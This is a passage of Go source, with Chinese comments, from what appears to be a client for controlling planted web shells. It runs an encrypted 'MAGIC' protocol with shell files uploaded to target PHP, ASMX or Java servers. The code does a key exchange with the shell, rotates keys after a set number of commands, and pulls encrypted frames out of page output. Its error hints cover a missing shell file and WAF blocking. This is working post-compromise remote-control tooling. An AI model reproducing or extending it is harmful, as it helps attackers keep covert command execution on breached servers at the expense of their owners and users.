	if !resp.OK() {
		return "", fmt.Errorf("MAGIC 拼接换根命令失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC 拼接换根响应")
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	if len(raw) < HandshakeFrameLen {
		return "", fmt.Errorf("%w: 换根响应只有 %d 字节", errResponseLost, len(raw))
	}
	r2, s, err := OpenHandshakeResponse(raw[:HandshakeFrameLen], key, prime)
	if err != nil {
		return "", fmt.Errorf("%w: 换根响应校验失败: %v", errResponseLost, err)
	}
	z, err := SharedSecret(prime, s, x)
	if err != nil {
		return "", err
	}
	root, err := DeriveRoot(z, key, cBytes, s, r, r2)
	if err != nil {
		return "", err
	}
	kNew, err := MixRoot(k, root)
	if err != nil {
		return "", err
	}
	out, err := OpenCommand(raw[HandshakeFrameLen:], kEnc, kMac, LabelResponse)
	if err != nil {
		return "", fmt.Errorf("%w: 命令响应校验失败: %v", errResponseLost, err)
	}
	old := e.sess
	e.sess = NewSession(kNew, kNew)
	old.Wipe()
	c.log.Debug("MAGIC 原地拼接换根", "url", req.URL, "lang", upper(req.Language))
	return string(out), nil
}

// ---- 握手/换根 ----

func (c *Client) handshake(ctx context.Context, req Request, key []byte, prime *big.Int, sess *Session) (*Session, error) {
	base := key
	if sess != nil && len(sess.KCur()) == KeyLen {
		base = sess.KCur()
	}
	x, err := c.newScalar()
	if err != nil {
		return nil, err
	}
	frame, cBytes, r, err := SealHandshakeRequest(key, prime, x)
	if err != nil {
		return nil, err
	}

	start := time.Now()
	resp := c.post(ctx, req, B64(frame))
	cost := time.Since(start)
	if resp.Failed() {
		return nil, fmt.Errorf("MAGIC 换根失败: %s", resp.Error)
	}
	if !resp.OK() {
		return nil, fmt.Errorf("MAGIC 换根失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC 换根响应")
	if err != nil {
		return nil, err
	}
	r2, s, err := OpenHandshakeResponse(raw, key, prime)
	if err != nil {
		return nil, fmt.Errorf("MAGIC 换根响应校验失败: %w", err)
	}
	z, err := SharedSecret(prime, s, x)
	if err != nil {
		return nil, err
	}
	root, err := DeriveRoot(z, key, cBytes, s, r, r2)
	if err != nil {
		return nil, err
	}
	kNew, err := MixRoot(base, root)
	if err != nil {
		return nil, err
	}
	if sess != nil {
		sess.Wipe()
	}
	ns := NewSession(kNew, kNew)
	c.log.Debug("MAGIC 换根完成", "url", req.URL, "cost", cost.Round(time.Millisecond))
	return ns, nil
}

// ---- 会话表 ----

func entryURL(raw string) string { return strings.TrimSpace(raw) }

func (c *Client) entry(req Request, fp, lang, extra string) *sessionEntry {
	key := entryURL(req.URL) + "\x00" + fp + "\x00" + lang
	if extra != "" {
		key += "\x00" + extra
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	e := c.entries[key]
	if e == nil {
		e = &sessionEntry{fp: fp, urlKey: entryURL(req.URL), lang: lang, piggyOK: true}
		c.entries[key] = e
	}
	return e
}

func (c *Client) phpMaxCommands() int {
	if c.PHPMaxCommands > 0 {
		return c.PHPMaxCommands
	}
	return DefaultPHPMaxCommands
}

func (c *Client) phpMaxBytes() int64 {
	if c.PHPMaxBytes > 0 {
		return c.PHPMaxBytes
	}
	return DefaultPHPMaxBytes
}

// phpRotationDue：当前链周期是否该换根。命令数按"触发命令也算旧根"提前一条，
// 保证一个根最多覆盖 N 条命令；字节数超限后的下一条命令触发（最多多一帧）。
func (c *Client) phpRotationDue(e *sessionEntry) bool {
	if e.sess == nil || len(e.sid) != SIDLen {
		return false
	}
	if e.frames >= c.phpMaxCommands()-1 {
		return true
	}
	return e.bytes >= c.phpMaxBytes()
}

// rotate 丢弃链和 SID（下一条命令用新 SID 重新握手）。
func (e *sessionEntry) rotate() {
	if e.sess != nil {
		e.sess.Wipe()
	}
	e.sess = nil
	e.sid = nil
	e.frames, e.bytes = 0, 0
	e.piggyOK = true
}

// resetPHPChain 只清链、保留 SID：同 scope 重试会原地覆盖目标端同一个状态文件。
func (e *sessionEntry) resetPHPChain() {
	if e.sess != nil {
		e.sess.Wipe()
	}
	e.sess = nil
}

func (e *sessionEntry) reset() {
	e.rotate()
	e.fp = ""
}

// ---- HTTP ----

func (c *Client) isASMX(req Request) bool {
	return strings.EqualFold(strings.TrimSpace(req.Language), "ASMX")
}

func (c *Client) post(ctx context.Context, req Request, body string) *httpx.Response {
	timeout := req.Timeout
	if timeout <= 0 {
		timeout = httpx.DefaultTimeout
	}
	opts := httpx.Options{
		Proxy:           req.Proxy,
		RequestCharset:  "UTF-8",
		ResponseCharset: "UTF-8",
		ReadTimeout:     timeout,
	}

	if c.isASMX(req) {
		headers := map[string]string{}
		for k, v := range req.Headers {
			switch strings.ToLower(k) {
			case "content-type", "soapaction":
				continue
			}
			headers[k] = v
		}
		opts.Headers = headers
		opts.ProtocolHeaders = map[string]string{
			"Content-Type": proto.SOAPContentType,
			"SOAPAction":   proto.SOAPAction,
		}
		return c.http.PostRaw(ctx, req.URL, asmx.Wrap(body), opts)
	}

	opts.Headers = req.Headers
	return c.http.PostRaw(ctx, req.URL, body, opts)
}

// responseFrame 把响应体解成协议帧：ASMX 先解 SOAP 信封，再 base64 解码。
// MAGIC v3 没有明文帧头，服务端回包就是一段 base64。
func (c *Client) responseFrame(req Request, body, what string) ([]byte, error) {
	raw := strings.TrimSpace(body)
	if raw == "" {
		return nil, fmt.Errorf("%s body 为空", what)
	}
	if c.isASMX(req) {
		raw = strings.TrimSpace(asmx.Unwrap(raw))
		if raw == "" {
			return nil, fmt.Errorf("%s：SOAP 响应里没有 <RunResult> 帧（服务端异常？）", what)
		}
	}
	if strings.HasPrefix(raw, "<") {
		return nil, fmt.Errorf("%s：URL 返回的是 HTML 页面而不是 MAGIC 帧（shell 文件不存在/路径错/被 WAF 拦截），"+
			"body=%s", what, Preview(raw, 200))
	}

	trimmed, ok := c.trimFrame(req, raw)
	if !ok {
		return nil, fmt.Errorf("%s：响应里找不到 base64 帧（body=%s）", what, Preview(raw, 200))
	}
	frame, err := Unb64(trimmed)
	if err == nil {
		return frame, nil
	}

	// 缓存的前后缀可能已过期（壳文件更新/站点追加动态内容）：丢掉缓存，
	// 用当前响应重新定位一次。仍然只消耗当前这一个包。
	c.dropFrame(req)
	if trimmed2, ok2 := c.trimFrame(req, raw); ok2 {
		if frame2, err2 := Unb64(trimmed2); err2 == nil {
			return frame2, nil
		}
	}
	return nil, fmt.Errorf("%s base64 解码失败: %w（body=%s）", what, err, Preview(raw, 200))
}

// trimFrame 用一次定位到的“最长 base64 游程”裁掉壳文件前后缀。
// 第一次定位会扫描当前响应；之后只做切片 + 采样校验，开销 O(1)。
func (c *Client) trimFrame(req Request, raw string) (string, bool) {
	key := req.URL + "\x00" + upper(req.Language)
	c.frameMu.Lock()
	ft := c.frames[key]
	c.frameMu.Unlock()
	if ft != nil {
		if out, ok := ft.Apply(raw); ok {
			return out, true
		}
	}
	ft, frame, ok := proto.NewFrameTrim(raw)
	if !ok {
		return "", false
	}
	c.frameMu.Lock()
	c.frames[key] = ft
	c.frameMu.Unlock()
	return frame, true
}

func (c *Client) dropFrame(req Request) {
	key := req.URL + "\x00" + upper(req.Language)
	c.frameMu.Lock()
	delete(c.frames, key)
	c.frameMu.Unlock()
}

// ---- 密钥 ----

func loadKey(req Request) ([]byte, string, error) {
	b64 := strings.TrimSpace(req.HMACKeyBase64)
	if b64 == "" {
		return nil, "", errors.New("MAGIC 未配置密钥: 加密器=MAGIC 但卡片没有 hmacKeyBase64")
	}
	key, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return nil, "", fmt.Errorf("MAGIC key 不是合法 base64: %w", err)
	}
	if len(key) != KeyLen {
		return nil, "", fmt.Errorf("MAGIC 密钥必须是 %d 字节 base64; 实际 %d 字节", KeyLen, len(key))
	}
	return key, Hex(SHA256(key)), nil
}

// explainServerError 把服务端状态码翻成可操作提示。
func explainServerError(resp *httpx.Response) string {
	body := strings.TrimSpace(resp.Body)
	contentType := strings.ToLower(resp.Headers.Get("Content-Type"))
	isHTML := strings.Contains(contentType, "text/html") ||
		strings.HasPrefix(strings.ToLower(body), "<!doctype") ||
		strings.HasPrefix(strings.ToLower(body), "<html")
	switch {
	case resp.Status == 440:
		return "链已失步/过期(440)：服务端当前链值与客户端不一致（TTL 120s / 16 次上限 / 响应连续丢失）。" +
			"客户端会自动换根重试；仍失败请检查 KEY 与 shell 是否一致。"
	case resp.Status == 400:
		return "服务端拒绝帧(400)：客户端 KEY/素数与服务端 shell 内嵌值不一致、帧损坏，或换根基准对不上。"
	case resp.Status == 404 && isHTML:
		return "HTTP 404：这个 URL 上没有找到 shell 文件 —— 服务器返回的是网页 404 页面（不是 MAGIC 协议帧）。" +
			"请检查卡片 URL/文件名，或先把生成的 shell 上传到该路径。"
	case resp.Status == 404:
		return "MAGIC 404：shell 已执行，但不认识这个帧 —— MAGIC v1 壳已失效，或客户端/服务端模板版本不一致；" +
			"请重新生成并部署 MAGIC v3 shell。"
	case resp.Status == 502 || resp.Status == 503 || resp.Status == 504:
		return fmt.Sprintf("HTTP %d：反向代理后面的 Tomcat/应用服务没起来（或上游地址不对），shell 还没被执行。", resp.Status)
	case resp.Status == 500 && strings.Contains(strings.ToUpper(body), "CHAIN"):
		return "链已失步(500/CHAIN)：服务端会话状态与客户端不一致，客户端会自动重新握手；仍失败请检查 KEY 与 shell 是否一致，或重新部署。"
	case resp.Status == 500:
		return "服务端 500：shell 内嵌的 KEY/素数不完整、目标缺少 bcmath/openssl（或 .NET/Java 加密能力），" +
			"或执行异常。"
	case resp.Status == 0:
		return resp.Error
	case body == "":
		return fmt.Sprintf("HTTP %d（空响应体）", resp.Status)
	default:
		return fmt.Sprintf("HTTP %d，服务端返回: %s", resp.Status, Preview(body, 300))
	}
}

func upper(s string) string { return strings.ToUpper(strings.TrimSpace(s)) }
